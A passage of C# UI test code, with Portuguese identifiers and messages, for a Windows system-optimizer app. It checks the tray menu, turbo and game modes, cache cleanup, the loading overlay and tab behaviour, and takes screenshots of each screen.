        Console.WriteLine("       repintado: " + pintura.Maior.ToString("P0") + " sem mudança, " + pinturaVisao.Maior.ToString("P0") + " com os segundos andando");
        Verificar(pintura.Maior == 0 && pinturaVisao.Maior > 0 && pinturaVisao.Maior < 0.3, "atualizar redesenha só o que mudou");
        Verificar(visao.Lista.Items.Cast<ListViewItem>().Single(l => l.Text == "Ligado há").SubItems[1].Text != segundo, "segundos de Ligado há andam sozinhos");
        var soRam = Sistema.LerSensores(new List<string> { "ram" });
        Verificar(soRam.Count == 1 + (soRam.ContainsKey("cputemp") ? 1 : 0) && soRam.ContainsKey("ram"), "painel do jogo lê só o que mostra");
        abas.SelectedIndex = 0;
        // Ícone perto do relógio: o menu de cada modo, o X que só esconde e o pedido de abrir vindo de outro processo.
        Func<string> menuBandeja = () => { j.MontarMenuBandeja(); return string.Join("|", j.Bandeja.ContextMenuStrip.Items.OfType<ToolStripMenuItem>().Select(i => i.Text)); };
        string menuNormal = menuBandeja();
        var menuJogo = j.Bandeja.ContextMenuStrip.Items.OfType<ToolStripMenuItem>().Single(i => i.Text == "Modo jogo").DropDownItems;
        Verificar(menuNormal == "Abrir o Otimizador|Ligar modo turbo|Modo jogo|Limpar caches e temporários|Sair" && menuJogo[menuJogo.Count - 1].Text == "Adicionar app ou jogo..." && j.Bandeja.Visible && j.Bandeja.Icon != null, "menu perto do relógio");
        j.Bandeja.ContextMenuStrip.Show(j, 300, 100);
        bombear();
        ((ToolStripMenuItem)j.Bandeja.ContextMenuStrip.Items[3]).ShowDropDown();
        bombear();
        using (var b = new Bitmap(j.Bandeja.ContextMenuStrip.Width, j.Bandeja.ContextMenuStrip.Height)) { j.Bandeja.ContextMenuStrip.DrawToBitmap(b, new Rectangle(Point.Empty, b.Size)); b.Save(Path.Combine(args[0], "bandeja.png")); }
        j.Bandeja.ContextMenuStrip.Close();
        Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado" });
        string menuTurbo = menuBandeja();
        Sistema.SalvarLinhas("modojogo.txt", new[] { "teste" });
        string menuModoJogo = menuBandeja();
        File.Delete(Path.Combine(Sistema.Pasta, "modojogo.txt"));
        File.Delete(Path.Combine(Sistema.Pasta, "turbo.txt"));
        Verificar(menuTurbo.Contains("|Encerrar Modo Turbo|") && menuModoJogo == "Abrir o Otimizador|Encerrar Modo Turbo", "menu com o turbo e com o modo jogo ligados");
        if (Sistema.AreaDeTrabalhoAberta)
        {
            j.Close();
            bool escondeu = !j.Visible && !j.IsDisposed;
            PostMessageW(j.Handle, Janela.PedidoAbrir, IntPtr.Zero, IntPtr.Zero);
            bombear();
            Verificar(escondeu && j.Visible, "o X esconde a janela e abrir de novo a traz de volta");
        }
        var limpos = Sistema.Limpeza().Select(i => i.Nome).Where(Sistema.CacheOuTemporario).ToList();
        Verificar(limpos.Contains("Temporários do Windows") && !limpos.Any(n => n.Contains("DirectX") || n.Contains("miniaturas") || n.StartsWith("Logs") || n.StartsWith("Downloads")), "limpeza rápida só pega caches e temporários");
        // Limpeza em andamento, com uma tarefa falsa: a tela de espera cobre só a aba dela.
        var pagLimpeza = paginas.Single(p => p.Text == "Limpeza");
        var limpeza = (Pagina)pagLimpeza.Tag;
        var fimLimpeza = new ManualResetEvent(false);
        abas.SelectedTab = pagLimpeza;
        var andamento = limpeza.Rodar(() => { fimLimpeza.WaitOne(); return ""; });
        bombear();
        Verificar(limpeza.Ocupada && limpeza.Espera.Visible && limpeza.TextoEspera.Text.StartsWith("Limpando") && !limpeza.Lista.Enabled && !limpeza.Rodape.Enabled, "limpeza mostra a tela de carregando");
        foto("limpando.png");
        abas.SelectedIndex = 2;
        var outra = (Pagina)abas.SelectedTab.Tag;
        var leitura = outra.Rodar(null);
        while (!leitura.IsCompleted) bombear();
        Verificar(outra.Lista.Enabled && !outra.Espera.Visible && outra.Lista.Items.Count > 0 && limpeza.Ocupada, "outra aba funciona durante a limpeza");
        abas.SelectedTab = pagLimpeza;
        bombear();
        Verificar(limpeza.Espera.Visible, "voltar para a limpeza ainda mostra o carregando");
        string ocupado = j.Ocupado();
        Verificar(ocupado != null && ocupado.Contains("Limpeza"), "fechar no meio da limpeza é bloqueado");
        fimLimpeza.Set();
        while (!andamento.IsCompleted) bombear();
        Verificar(!limpeza.Ocupada && !limpeza.Espera.Visible && limpeza.Lista.Enabled && limpeza.Rodape.Enabled && limpeza.Lista.Items.Count > 0, "lista volta ao terminar a limpeza");
        leitura = outra.Rodar(null);
        Verificar(j.Ocupado() == null, "só ler uma lista não impede de fechar");
        while (!leitura.IsCompleted) bombear();
        andamento = limpeza.Rodar(() => { throw new InvalidOperationException(""); });
        while (!andamento.IsCompleted) bombear();
        Verificar(!limpeza.Ocupada && !limpeza.Espera.Visible && limpeza.Lista.Enabled, "erro na limpeza não prende a tela");
        abas.SelectedIndex = 0;
        caixa.Checked = true;
        Application.DoEvents();
        foto("jogo.png");
        abas.SelectedIndex = 1;
        j.MostrarJogos();
        caixa.Checked = true;
        bombear();
        foto("jogo-opcoes.png");
        soTurbo.Checked = true;
        for (int i = 0; i < abas.TabCount; i++)
        {
            abas.SelectedIndex = i;
            Application.DoEvents();
            Verificar(abas.TabPages[i].Controls.OfType<ListView>().Single().Items.Count > 0, "aba " + abas.TabPages[i].Text);
            foto("aba" + i + ".png");
            var l = abas.TabPages[i].Controls.OfType<ListView>().Single();
            Verificar(l.Columns.Cast<ColumnHeader>().Sum(c => c.Width) <= l.ClientSize.Width, "colunas cabem em " + abas.TabPages[i].Text);
        }
        // Outro programa pede para fechar as janelas auxiliares; depois, o "Sair" do ícone, com a janela escondida.
        j.Monitor.Painel.Dona.CreateControl();
        PostMessageW(j.Monitor.Painel.Dona.Handle, 0x10, IntPtr.Zero, IntPtr.Zero);
        PostMessageW(j.Monitor.Painel.Handle, 0x10, IntPtr.Zero, IntPtr.Zero);
        bombear();
        Verificar(!j.Monitor.Painel.IsDisposed && j.Monitor.Painel.Owner != null, "o painel do monitoramento não fecha sozinho");
        j.Monitor.Painel.Dona.Dispose(); // como se tivesse sumido antes
        while (j.Ocupado() != null) bombear();
        j.Hide();
        j.MontarMenuBandeja();
        j.Bandeja.ContextMenuStrip.Items.Cast<ToolStripItem>().Last().PerformClick();
        Verificar(j.IsDisposed, "Sair fecha o programa");
    }
}
